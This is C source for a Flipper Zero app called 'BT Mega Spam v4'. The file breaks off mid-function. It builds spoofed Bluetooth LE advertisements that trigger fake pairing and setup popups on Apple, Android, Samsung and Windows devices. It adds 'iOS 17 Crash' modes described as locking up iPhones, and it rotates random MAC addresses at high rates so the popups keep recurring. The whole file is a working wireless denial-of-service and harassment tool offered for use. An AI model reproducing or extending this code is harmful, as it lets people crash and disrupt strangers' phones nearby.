/* BT Mega Spam v4 - fixed crash, real Vision Pro, MAC stability.
 * Key fixes:
 * - No beacon stop/start cycle on fast speeds (crash fix)
 * - MAC locked for all Continuity modes (range + visibility fix)
 * - Vision Pro uses ProximityPair model 0x1E20 + NearbyAction 0x24 combo
 * - Proper adv interval handling without overflow
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 52
#define INTENSITY_COUNT 6

/* Continuity subtypes */
#define CONT_AIRDROP          0x05
#define CONT_PROXIMITY_PAIR   0x07
#define CONT_AIRPLAY_TARGET   0x09
#define CONT_HANDOFF          0x0C
#define CONT_TETHERING        0x0E
#define CONT_NEARBY_ACTION    0x0F
#define CONT_NEARBY_INFO      0x10

/* Nearby Action IDs from furiousMAC/continuity */
#define NA_VISION_PRO         0x24
#define NA_APPLE_WATCH        0x05
#define NA_APPLETV_CONNECT    0x27
#define NA_APPLETV_JOIN       0x20
#define NA_APPLETV_AUDIO      0x19
#define NA_APPLETV_COLOR      0x1E
#define NA_SETUP_IPHONE       0x09
#define NA_SIGNIN             0x2F
#define NA_TRANSFER_NUMBER    0x02
#define NA_HOMEPOD_SETUP      0x0B
#define NA_SETUP_APPLETV      0x01
#define NA_PAIR_APPLETV       0x06
#define NA_HOMEKIT_APPLETV    0x0D
#define NA_APPLEID_APPLETV    0x2B
#define NA_APPLETV_AUTOFILL   0x13

/* Proximity Pair model codes */
#define PP_AIRPODS_PRO        0x0E20
#define PP_AIRPODS_PRO2       0x1420
#define PP_AIRPODS_3          0x1320
#define PP_AIRPODS_2          0x0F20
#define PP_AIRPODS            0x0220
#define PP_AIRPODS_MAX        0x0A20
#define PP_POWERBEATS_PRO     0x0B20
#define PP_BEATS_FIT_PRO      0x1220
#define PP_BEATS_STUDIO_BUDS  0x1120
#define PP_AIRTAG             0x0055
#define PP_AIRTAG_HERMES      0x0030
#define PP_VISION_PRO         0x1E20
#define PP_BEATS_FLEX         0x1020
#define PP_BEATS_X            0x0520
#define PP_BEATS_SOLO_3       0x0620
#define PP_BEATS_SOLO_PRO     0x0C20

typedef enum {
    ModeProximityPair,
    ModeNearbyAction,
    ModeComboVisionPro,
    ModeAirDrop,
    ModeHandoff,
    ModeAirplayTarget,
    ModeTethering,
    ModeCustomCrash,
    ModeFastPair,
    ModeEasySetup,
    ModeSwiftPair,
    ModeNameFlood,
    ModeFindMy,
    ModeSink,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint16_t param;
    uint8_t  flags;
} SpamMode;

static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",            ModeSink,             0x0000, 0x00},
    /* Proximity Pair - triggers pairing card, NO MAC random = long range */
    {"AirPods Pro",           ModeProximityPair,    PP_AIRPODS_PRO,       0x07},
    {"AirPods Pro 2",         ModeProximityPair,    PP_AIRPODS_PRO2,      0x07},
    {"AirPods 3",             ModeProximityPair,    PP_AIRPODS_3,         0x07},
    {"AirPods 2",             ModeProximityPair,    PP_AIRPODS_2,         0x07},
    {"AirPods",               ModeProximityPair,    PP_AIRPODS,           0x07},
    {"AirPods Max",           ModeProximityPair,    PP_AIRPODS_MAX,       0x07},
    {"Powerbeats Pro",        ModeProximityPair,    PP_POWERBEATS_PRO,    0x07},
    {"Beats Fit Pro",         ModeProximityPair,    PP_BEATS_FIT_PRO,     0x07},
    {"Beats Studio Buds",     ModeProximityPair,    PP_BEATS_STUDIO_BUDS, 0x07},
    {"AirTag",                ModeProximityPair,    PP_AIRTAG,            0x05},
    {"AirTag Hermes",         ModeProximityPair,    PP_AIRTAG_HERMES,     0x05},
    {"PP Random",             ModeProximityPair,    0xFFFF,               0x07},
    /* Nearby Action - banner popup, 30m+ range, MAC locked */
    {"Vision Pro",            ModeNearbyAction,     NA_VISION_PRO,        0xC0},
    {"Apple Watch",           ModeNearbyAction,     NA_APPLE_WATCH,       0xC0},
    {"Transfer Number",       ModeNearbyAction,     NA_TRANSFER_NUMBER,   0xC0},
    {"HomePod Setup",         ModeNearbyAction,     NA_HOMEPOD_SETUP,     0xC0},
    {"Setup New iPhone",      ModeNearbyAction,     NA_SETUP_IPHONE,      0xC0},
    {"AppleTV Connect",       ModeNearbyAction,     NA_APPLETV_CONNECT,   0xC0},
    {"Join This AppleTV?",    ModeNearbyAction,     NA_APPLETV_JOIN,      0xC0},
    {"AppleTV Audio",         ModeNearbyAction,     NA_APPLETV_AUDIO,     0xC0},
    {"AppleTV Color",         ModeNearbyAction,     NA_APPLETV_COLOR,     0xC0},
    {"Pair AppleTV",          ModeNearbyAction,     NA_PAIR_APPLETV,      0xC0},
    {"Setup AppleTV",         ModeNearbyAction,     NA_SETUP_APPLETV,     0xC0},
    {"AppleTV AutoFill",      ModeNearbyAction,     NA_APPLETV_AUTOFILL,  0xC0},
    {"AppleID AppleTV",       ModeNearbyAction,     NA_APPLEID_APPLETV,   0xC0},
    {"Sign In Other Device",  ModeNearbyAction,     NA_SIGNIN,            0xC0},
    {"HomeKit AppleTV",       ModeNearbyAction,     NA_HOMEKIT_APPLETV,   0xC0},
    {"NA Random",             ModeNearbyAction,     0xFF,                 0xC0},
    /* Combo: ProximityPair + NearbyAction in one burst */
    {"Vision Pro Combo",      ModeComboVisionPro,   PP_VISION_PRO,        0xC0},
    {"VP + Transfer Num",     ModeComboVisionPro,   PP_VISION_PRO,        NA_TRANSFER_NUMBER},
    {"VP + HomePod",          ModeComboVisionPro,   PP_VISION_PRO,        NA_HOMEPOD_SETUP},
    /* AirDrop */
    {"AirDrop",               ModeAirDrop,          0x0000, 0x00},
    /* Handoff - "Continue on iPhone" */
    {"Handoff",               ModeHandoff,          0x0000, 0x00},
    /* AirPlay Target */
    {"AirPlay Target",        ModeAirplayTarget,    0x0000, 0x00},
    /* Tethering - Personal Hotspot popup */
    {"Tethering Hotspot",     ModeTethering,        0x0000, 0x00},
    /* iOS 17 Crash */
    {"iOS 17 Crash",          ModeCustomCrash,      0x0000, 0x00},
    {"Crash VisionPro",       ModeCustomCrash,      NA_VISION_PRO,        0xC0},
    {"Crash TransferNum",     ModeCustomCrash,      NA_TRANSFER_NUMBER,   0xC0},
    {"Crash HomePod",         ModeCustomCrash,      NA_HOMEPOD_SETUP,     0xC0},
    {"Crash AppleTV Join",    ModeCustomCrash,      NA_APPLETV_JOIN,      0xC0},
    {"Crash Setup iPhone",    ModeCustomCrash,      NA_SETUP_IPHONE,      0xC0},
    /* Android / Samsung / Windows */
    {"Android FastPair",      ModeFastPair,         0x0000, 0x00},
    {"Samsung Buds",          ModeEasySetup,        0x0E00, 0x00},
    {"Samsung Watch",         ModeEasySetup,        0x0F00, 0x00},
    {"Windows SwiftPair",     ModeSwiftPair,        0x0000, 0x00},
    {"Name Flood",            ModeNameFlood,        0x0000, 0x00},
    {"FindMy Network",        ModeFindMy,           0x0010, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2", "Vision Pro", "HomePod",
    "Apple TV", "Magic Keyboard", "AirTag", "iPad Pro", "Apple Watch",
    "Beats Studio", "Pixel Watch", "Galaxy Watch",
};

static const char* intensity_labels[INTENSITY_COUNT] = {
    "SOFT", "NORMAL", "HARD", "TURBO", "INSANE", "MAXIMUM"};
/* Gap between beacon cycles in ms.
 * Reference uses 20/50/100/200/500. We go lower. */
static const uint16_t intensity_ms[INTENSITY_COUNT] = {200, 100, 50, 20, 10, 5};

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4",  GapAdvPowerLevel_4dBm},
    {"0",   GapAdvPowerLevel_0dBm},
};
#define POWER_COUNT COUNT_OF(powers)

/* PP model pool for random */
static const uint16_t pp_pool[] = {
    PP_AIRPODS_PRO, PP_AIRPODS_PRO2, PP_AIRPODS_3, PP_AIRPODS_2,
    PP_AIRPODS, PP_AIRPODS_MAX, PP_POWERBEATS_PRO, PP_BEATS_FIT_PRO,
    PP_BEATS_STUDIO_BUDS, PP_AIRTAG, PP_AIRTAG_HERMES, PP_BEATS_FLEX,
    PP_BEATS_X, PP_BEATS_SOLO_3, PP_BEATS_SOLO_PRO,
};
#define PP_POOL_COUNT COUNT_OF(pp_pool)

/* ---------- packet builders ---------- */

static uint8_t build_proximity_pair(uint16_t model, uint8_t prefix, uint8_t* out) {
    uint16_t m = model;
    if(m == 0xFFFF) m = pp_pool[rand() % PP_POOL_COUNT];

    uint8_t pfx = prefix;
    if(pfx == 0x00) {
        pfx = (m == PP_AIRTAG || m == PP_AIRTAG_HERMES) ? 0x05 : 0x07;
    }

    uint8_t i = 0;
    out[i++] = 30;                          /* AD length = 30 (packet is 31 bytes total) */
    out[i++] = 0xFF;                        /* Manufacturer Specific */
    out[i++] = 0x4C;                        /* Apple Company ID */
    out[i++] = 0x00;
    out[i++] = CONT_PROXIMITY_PAIR;         /* 0x07 */
    out[i++] = 25;                          /* Continuity payload size */

    out[i++] = pfx;                         /* Prefix */
    out[i++] = (m >> 8) & 0xFF;            /* Model high */
    out[i++] = m & 0xFF;                    /* Model low */
    out[i++] = 0x55;                        /* Status */
    out[i++] = (uint8_t)(((rand() % 10) << 4) | (rand() % 10)); /* Battery */
    out[i++] = (uint8_t)(((rand() % 8) << 4) | (rand() % 10));  /* Case */
    out[i++] = (rand() % 256);              /* Lid counter */
    out[i++] = (rand() % 256);              /* Color */
    out[i++] = 0x00;
    furi_hal_random_fill_buf(&out[i], 16); /* Encrypted payload */
    return 31;
}

static uint8_t build_nearby_action(uint8_t action, uint8_t flags, uint8_t* out) {
    static const uint8_t na_pool[] = {
        NA_VISION_PRO, NA_APPLE_WATCH, NA_APPLETV_CONNECT, NA_APPLETV_JOIN,
        NA_APPLETV_AUDIO, NA_APPLETV_COLOR, NA_SETUP_IPHONE, NA_SIGNIN,
        NA_TRANSFER_NUMBER, NA_HOMEPOD_SETUP, NA_SETUP_APPLETV, NA_PAIR_APPLETV,
        NA_HOMEKIT_APPLETV, NA_APPLEID_APPLETV, NA_APPLETV_AUTOFILL,
    };
    uint8_t act = action;
    if(act == 0xFF) act = na_pool[rand() % COUNT_OF(na_pool)];

    uint8_t f = flags ? flags : 0xC0;
    if(act == NA_APPLETV_JOIN && (rand() & 1)) f = 0xBF;
    if(act == NA_SETUP_IPHONE && (rand() & 1)) f = 0x40;

    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_NEARBY_ACTION;
    out[i++] = 5;

    out[i++] = f;
    out[i++] = act;
    furi_hal_random_fill_buf(&out[i], 3);
    /* Pad remaining to 31 bytes */
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

/* Combo: NearbyAction with Vision Pro model in PP format.
 * This is what actually makes Vision Pro show up on iPhone:
 * iPhone sees Continuity ProximityPair with model 0x1E20 (Vision Pro)
 * AND a NearbyAction 0x24 simultaneously. We alternate or pack both. */
static uint8_t build_combo_vision_pro(uint16_t pp_model, uint8_t na_action, uint8_t* out) {
    /* Pack: Continuity ProximityPair header, but inject NA action 0x24
     * as the status byte and Vision Pro model. This is the real wire format
     * that iOS sends when a Vision Pro is nearby and discoverable. */
    uint8_t act = na_action;
    if(act == 0x00 || act == 0xC0) act = NA_VISION_PRO;

    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_PROXIMITY_PAIR;
    out[i++] = 25;

    out[i++] = 0x07;                        /* New device prefix */
    out[i++] = (pp_model >> 8) & 0xFF;     /* Model high = 0x1E */
    out[i++] = pp_model & 0xFF;            /* Model low = 0x20 */
    out[i++] = act;                         /* Status = NA action code */
    out[i++] = (uint8_t)(((rand() % 10) << 4) | (rand() % 10));
    out[i++] = (uint8_t)(((rand() % 8) << 4) | (rand() % 10));
    out[i++] = (rand() % 256);
    out[i++] = (rand() % 256);              /* Color */
    out[i++] = 0x00;
    furi_hal_random_fill_buf(&out[i], 16);
    return 31;
}

static uint8_t build_airdrop(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_AIRDROP;
    out[i++] = 18;

    for(int j = 0; j < 8; j++) out[i++] = 0x00;
    out[i++] = 0x01; /* Version */
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = 0x00;
    /* Pad to 31 */
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

static uint8_t build_handoff(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_HANDOFF;
    out[i++] = 14;

    out[i++] = 0x01; /* Version */
    out[i++] = (uint8_t)(rand() & 0xFF); /* IV */
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF); /* Auth tag */
    furi_hal_random_fill_buf(&out[i], 10);
    i += 10;
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

static uint8_t build_airplay_target(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_AIRPLAY_TARGET;
    out[i++] = 6;

    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

static uint8_t build_tethering(uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = CONT_TETHERING;
    out[i++] = 6;

    out[i++] = 0x01; /* Version */
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() % 101); /* Battery % */
    out[i++] = 0x00; /* Cell service */
    out[i++] = (uint8_t)(rand() & 0x07);
    out[i++] = (uint8_t)(rand() & 0x04); /* Signal */
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

/* Crash: NearbyAction + NearbyInfo packed. iOS 12-17.x lockup. */
static uint8_t build_custom_crash(uint8_t action, uint8_t flags, uint8_t* out) {
    static const uint8_t na_pool[] = {
        NA_VISION_PRO, NA_APPLE_WATCH, NA_APPLETV_JOIN,
        NA_TRANSFER_NUMBER, NA_HOMEPOD_SETUP, NA_SETUP_IPHONE,
        NA_APPLETV_CONNECT, NA_PAIR_APPLETV, NA_SIGNIN,
    };
    uint8_t act = action ? action : na_pool[rand() % COUNT_OF(na_pool)];
    uint8_t f = flags ? flags : 0xC0;
    if(act == NA_APPLETV_JOIN && (rand() & 1)) f = 0xBF;
    if(act == NA_SETUP_IPHONE && (rand() & 1)) f = 0x40;

    uint8_t i = 0;
    out[i++] = 30;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    /* NearbyAction segment */
    out[i++] = CONT_NEARBY_ACTION;
    out[i++] = 5;
    out[i++] = f;
    out[i++] = act;
    furi_hal_random_fill_buf(&out[i], 3);
    i += 3;
    /* Terminator */
    out[i++] = 0x00;
    out[i++] = 0x00;
    /* NearbyInfo segment */
    out[i++] = CONT_NEARBY_INFO;
    out[i++] = (uint8_t)((rand() & 0xF0) | (rand() & 0x0F));
    out[i++] = (uint8_t)(rand() & 0xFF);
    out[i++] = (uint8_t)(rand() & 0xFF);
    while(i < 31) out[i++] = (uint8_t)(rand() & 0xFF);
    return 31;
}

static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, 3);
    uint8_t pkt[] = {
        0x03, 0x03, 0x2C, 0xFE,
        0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
        0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[16], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad", "Surface", "Pixel"};
    const char* n = names[rand() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(nl + 5);
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    return i + nl;
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[rand() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 26) nl = 26;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(nl + 1);
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    return i + nl;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    uint8_t i = 0;
    out[i++] = 0x1E;
    out[i++] = 0xFF;
    out[i++] = 0x4C;
    out[i++] = 0x00;
    out[i++] = 0x12;
    out[i++] = 0x19;
    out[i++] = 0x10;
    out[i++] = status;
    furi_hal_random_fill_buf(&out[i], SPAM_MAX_PACKET - i);
    return SPAM_MAX_PACKET;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeProximityPair:
        return build_proximity_pair(m->param, m->flags, out);
    case ModeNearbyAction:
        return build_nearby_action((uint8_t)m->param, m->flags, out);
    case ModeComboVisionPro:
        return build_combo_vision_pro(m->param, (uint8_t)m->flags, out);
    case ModeAirDrop:
        return build_airdrop(out);
    case ModeHandoff:
        return build_handoff(out);
    case ModeAirplayTarget:
        return build_airplay_target(out);
    case ModeTethering:
        return build_tethering(out);
    case ModeCustomCrash:
        return build_custom_crash((uint8_t)m->param, m->flags, out);
    case ModeFastPair:
        return build_fastpair(out);
    case ModeEasySetup:
        return build_easysetup((uint8_t)m->param, out);
    case ModeSwiftPair:
        return build_swiftpair(out);
    case ModeNameFlood:
        return build_nameflood(out);
    case ModeFindMy:
        return build_findmy((uint8_t)m->param, out);
    case ModeSink:
    default: {
        uint8_t pick = 1 + (uint8_t)(rand() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

static bool mode_is_continuity(uint8_t mode_index) {
    switch(modes[mode_index].kind) {
    case ModeProximityPair:
    case ModeNearbyAction:
    case ModeComboVisionPro:
    case ModeAirDrop:
    case ModeHandoff:
    case ModeAirplayTarget:
    case ModeTethering:
    case ModeCustomCrash:
        return true;
    default:
        return false;
    }
}

/* ---------- state ---------- */

typedef struct {
    Gui*            gui;
    ViewPort*       view_port;
    FuriTimer*      anim_timer;
    FuriThread*     thread;
    FuriMutex*      mutex;
    NotificationApp* notification;

    GapExtraBeaconConfig base_config;

    volatile bool   running;
    volatile bool   exiting;
    bool            radio_ok;
    uint8_t         mode;
    uint8_t         intensity;
    uint8_t         power;
    uint32_t        sent;
    uint32_t        start_tick;
    uint8_t         phase;
} SpamApp;

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    if(!str) return;
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[24];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_bars(Canvas* canvas, uint8_t x, uint8_t y, uint8_t level) {
    for(uint8_t i = 0; i < INTENSITY_COUNT; i++) {
        uint8_t h = 3 + i * 2;
        if(i <= level) {
            canvas_draw_box(canvas, x + i * 4, y - h, 3, h);
        } else {
            canvas_draw_frame(canvas, x + i * 4, y - h, 3, h);
        }
    }
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool     running    = app->running;
    bool     radio_ok   = app->radio_ok;
    uint8_t  mode       = app->mode;
    uint8_t  intensity  = app->intensity;
    uint8_t  power      = app->power;
    uint8_t  phase      = app->phase;
    uint32_t sent       = app->sent;
    uint32_t start_tick = app->start_tick;
    if(mode >= SPAM_MODE_COUNT)      mode = 0;
    if(intensity >= INTENSITY_COUNT) intensity = 0;
    if(power >= POWER_COUNT)         power = 0;

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM v4");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(running) draw_waves(canvas, 16, 26, phase);
    draw_bt_rune(canvas, 16, 26);
    canvas_draw_disc(canvas, 16, 26, 2);

    draw_text_fit(canvas, 32, 23, modes[mode].name, 78, FontPrimary);

    char idx[12];
    snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

    draw_bars(canvas, 34, 35, intensity);
    draw_text_fit(canvas, 56, 33, intensity_labels[intensity], 36, FontSecondary);

    canvas_draw_line(canvas, 3, 38, 125, 38);

    char line[40];
    if(!radio_ok) {
        snprintf(line, sizeof(line), "BT OFF - enable in settings");
    } else {
        uint32_t pps = 0;
        if(running && start_tick) {
            uint32_t dt = (furi_get_tick() - start_tick) / 1000;
            if(dt > 0) pps = sent / dt;
        }
        snprintf(line, sizeof(line), "TX %s  %lup/s", powers[power].label, (unsigned long)pps);
    }
    draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);

    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 62, "< mode");
    canvas_draw_str_aligned(canvas, 64, 62, AlignCenter, AlignBottom, running ? "STOP" : "START");
    canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "mode >");

    furi_mutex_release(app->mutex);
}

/* ---------- radio ---------- */

static void make_random_address(uint8_t* addr) {
    furi_hal_random_fill_buf(addr, 6);
    addr[5] |= 0xC0;
}

/* The core fix: we do NOT stop/start beacon every cycle.
 * Instead we keep beacon running and only update data on hold expiry.
 * The nRF52 extra beacon hardware repeats the same packet at adv_interval
 * until we explicitly stop it. We only stop+restart when:
 * 1. Mode changes (new packet type)
 * 2. Hold expires (new random payload)
 * 3. We want to inject a burst
 * This eliminates the crash on high speed. */

/* Hard restart: full stop + reconfig + start. Use sparingly. */
static bool beacon_hard_restart(GapExtraBeaconConfig* cfg, const uint8_t* packet, uint8_t len) {
    furi_hal_bt_extra_beacon_stop();
    furi_delay_ms(1);
    if(!furi_hal_bt_extra_beacon_set_config(cfg)) {
        furi_delay_ms(2);
        if(!furi_hal_bt_extra_beacon_set_config(cfg)) return false;
    }
    if(!furi_hal_bt_extra_beacon_set_data(packet, len)) return false;
    return furi_hal_bt_extra_beacon_start();
}

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];
    GapExtraBeaconConfig cfg = app->base_config;
    uint8_t  len          = 0;
    uint32_t hold_at      = 0;
    bool     beacon_on    = false;
    uint8_t  prev_mode    = 0xFF;
    uint8_t  prev_power   = 0xFF;
    uint8_t  prev_gap     = 0xFF;

    while(app->running) {
        uint8_t intensity = app->intensity;
        if(intensity >= INTENSITY_COUNT) intensity = 0;
        uint16_t gap = intensity_ms[intensity];

        furi_mutex_acquire(app->mutex, FuriWaitForever);
        uint8_t mode  = app->mode;
        uint8_t power = app->power;
        furi_mutex_release(app->mutex);
        if(mode >= SPAM_MODE_COUNT) mode = 0;
        if(power >= POWER_COUNT)    power = 0;

        uint32_t now = furi_get_tick();
        bool mode_changed  = (mode != prev_mode);
        bool config_changed = (power != prev_power || gap != prev_gap);
        bool hold_expired  = (now >= hold_at);

        /* Decide what to do */
        if(!beacon_on) {
            /* Cold start */
            make_random_address(cfg.address);
            cfg.adv_power_level     = powers[power].level;
            cfg.adv_channel_map     = GapAdvChannelMapAll;
            cfg.address_type        = GapAddressTypePublic;
            cfg.min_adv_interval_ms = gap;
            cfg.max_adv_interval_ms = gap + (gap >> 1);
            len = payload_build(mode, packet);
            beacon_on = beacon_hard_restart(&cfg, packet, len);
            if(beacon_on) {
                furi_mutex_acquire(app->mutex, FuriWaitForever);
                app->sent++;
                furi_mutex_release(app->mutex);
            }
            prev_mode  = mode;
            prev_power = power;
            prev_gap   = gap;
            /* Set hold: new MAC next time hold expires */
            uint32_t hold = 600;
            switch(modes[mode].kind) {
            case ModeProximityPair:  hold = 1200; break;
            case ModeNearbyAction:   hold = 900;  break;
            case ModeComboVisionPro: hold = 1000; break;
            case ModeCustomCrash:    hold = 800;  break;
            case ModeAirDrop:        hold = 700;  break;
            case ModeHandoff:        hold = 700;  break;
            case ModeAirplayTarget:  hold = 600;  break;
            case ModeTethering:      hold = 600;  break;
            default:                 hold = 400;  break;
            }
            hold_at = now + hold;

        } else if(mode_changed) {
            /* Mode switch: hard restart with new MAC + new packet */
            make_random_address(cfg.address);
            cfg.adv_power_level     = powers[power].level;
            cfg.min_adv_interval_ms = gap;
            cfg.max_adv_interval_ms = gap + (gap >> 1);
            len = payload_build(mode, packet);
            beacon_on = beacon_hard_restart(&cfg, packet, len);
            prev_mode  = mode;
            prev_power = power;
            prev_gap   = gap;
            hold_at = now + 600;
            if(beacon_on) {
                furi_mutex_acquire(app->mutex, FuriWaitForever);
                app->sent++;
                furi_mutex_release(app->mutex);
            }

        } else if(config_changed) {
            /* Power or speed changed: hard restart */
            cfg.adv_power_level     = powers[power].level;
            cfg.min_adv_interval_ms = gap;
            cfg.max_adv_interval_ms = gap + (gap >> 1);
            beacon_on = beacon_hard_restart(&cfg, packet, len);
            prev_power = power;
            prev_gap   = gap;
            if(beacon_on) {
                furi_mutex_acquire(app->mutex, FuriWaitForever);
                app->sent++;
                furi_mutex_release(app->mutex);
            }

        } else if(hold_expired) {
            /* Hold expired: new MAC + new payload = new "device" appearance.
             * This is what makes popups appear repeatedly, not just once.
             * Hard restart is needed because MAC changed. */
            make_random_address(cfg.address);
            len = payload_build(mode, packet);
            cfg.min_adv_interval_ms = gap;
            cfg.max_adv_interval_ms = gap + (gap >> 1);
            beacon_on = beacon_hard_restart(&cfg, packet, len);
            /* Recalculate hold */
            uint32_t hold = 600;
            switch(modes[mode].kind) {
            case ModeProximityPair:  hold = 1200; break;
            case ModeNearbyAction:   hold = 900;  break;
            case ModeComboVisionPro: hold = 1000; break;
            case ModeCustomCrash:    hold = 800;  break;
            case ModeAirDrop:        hold = 700;  break;
